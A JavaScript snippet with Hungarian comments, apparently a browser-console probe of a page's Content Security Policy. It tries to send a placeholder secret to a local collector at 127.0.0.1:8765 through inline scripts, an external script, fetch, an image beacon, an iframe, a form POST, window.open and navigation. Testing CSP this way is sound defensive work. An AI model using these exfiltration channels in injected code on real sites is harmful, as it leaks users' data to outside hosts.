// A fejlesztői konzolba illesztve: mit tehetne egy bejuttatott kód?
(async () => {
  const cel = "http://127.0.0.1:8765";
  const ki = {};
  const var_ = (ms) => new Promise((r) => setTimeout(r, ms));
  const tesz = (html) => document.body.insertAdjacentHTML("beforeend", html);
  const sertes = [];
  document.addEventListener("securitypolicyviolation", (e) => {
    sertes.push(e.effectiveDirective);
  });

  tesz('<img src="x" onerror="window.a1 = 1">');
  const s = document.createElement("script");
  s.textContent = "window.a2 = 1";
  document.head.append(s);
  const t = document.createElement("script");
  t.src = `${cel}/szkript.js`;
  document.head.append(t);
  await fetch(`${cel}/fetch?titok`).catch((h) => (ki.fetch = String(h)));
  new Image().src = `${cel}/kep?titok`;
  tesz(`<iframe src="${cel}/keret"></iframe>`);
  tesz(`<form id="ur" action="${cel}/urlap" method="post"><input name="t" value="titok"></form>`);
  document.querySelector("#ur").submit();
  await var_(800);
  ki.onerror = window.a1 === 1;
  ki.beagyazott_szkript = window.a2 === 1;
  ki.szabalysertesek = sertes;
  window.open(`${cel}/ablak?titok`);
  await var_(400);
  console.log(ki);
  location.href = `${cel}/navig?${encodeURIComponent(JSON.stringify(ki))}`;
})();
